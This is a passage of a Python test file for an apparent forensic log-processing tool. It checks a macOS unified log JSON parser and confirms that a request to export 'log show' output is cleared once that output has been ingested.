    assert (got.event_type, kind, got.columns["target_account"], got.columns["src_ip"], got.times[0].raw) == \
        ("logon", "logon", "bob", "203.0.113.9", "2022-10-22T10:11:12.345678+09:00")
    iterator = orjson.dumps({"time": 1666430400123456789, "message": "x", "process": "/usr/libexec/xpcproxy", "pid": 1,
                             "subsystem": "com.apple.xpc", "category": "", "log_type": "Info", "process_uuid": "U"})
    (two,) = rows(mac.UnifiedLogJsonParser(), iterator + b"\n", "root:u/out/unifiedlog.jsonl")
    got, _ = typed(two.fields, "macos_unified_log")
    assert (got.event_type, got.channel, got.times[0].raw) == (None, "com.apple.xpc", 1666430400123456)
    array = b"[" + line + b"," + iterator + b"]"
    assert len(rows(mac.UnifiedLogJsonParser(), array, "root:u/out/log_show.json")) == 2


# --- what is still asked for -----------------------------------------------------------------------------------

@pytest.fixture
def case(tmp_path):
    made = Case(tmp_path)
    yield made
    made.close()


def _codes(case):
    with reader(case) as conn:
        return {(i.code, i.artifact) for i in expect.collection_requests(conn).items}


def test_the_raw_unified_log_asks_for_log_show_until_its_output_is_in(case):
    case.stream([rec("x", artifact="evtx")])        # the host
    case.pending("private/var/db/diagnostics/Persist/0000000000000001.tracev3")
    assert ("unified_log_not_exported", "macos_unified_log") in _codes(case)
    out = case.stream([rec("u", artifact="macos_unified_log")], artifact="macos_unified_log", name="out/log_show.ndjson")
    with connect.immediate(case.conn):
        case.conn.execute("UPDATE streams SET parser = 'macos_unified_log_json' WHERE stream_id = ?", (out._stream.stream_id,))
    assert ("unified_log_not_exported", "macos_unified_log") not in _codes(case)
